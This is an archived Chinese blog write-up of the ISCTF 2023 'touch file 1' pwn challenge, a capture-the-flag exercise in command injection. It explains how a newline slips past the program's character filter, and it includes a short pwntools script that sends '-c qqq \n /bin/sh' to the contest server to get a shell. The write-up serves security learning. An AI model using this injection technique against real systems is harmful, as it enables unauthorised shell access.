---
title: isctf2023 - touch file 1
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/04/touch_file1
published_at: '2023-12-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- shell jail
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:75ce3a0b3488292900421f2329657f3001bcb989511468763b111d7dcefd2fe0
---

> **原文标题**：isctf2023 - touch file 1
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/04/touch_file1>
> **发布日期**：2023-12-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

保护全开
ghidra分析为64位程序

## 解题思路

考察命令注入，进入touch后存在字符检查，把大部分字符都ban了，
但是想到平时输命令都是按回车执行的，那么利用换行能不能结束touch命令呢？

给新手提个醒，read函数虽然是按'\n'截断输入的，但是将'\n'包含在payload中发送过去时，
只要不是最后一个字符，就不会被截断

测试一下，成功拿到shell

## EXPLOIT

```iseeu
from pwn import *
sh = remote('43.249.195.138', 20440)
sh.sendline(b'1')

sh.sendline(b'-c qqq \n /bin/sh')

sh.interactive()
```

Done.
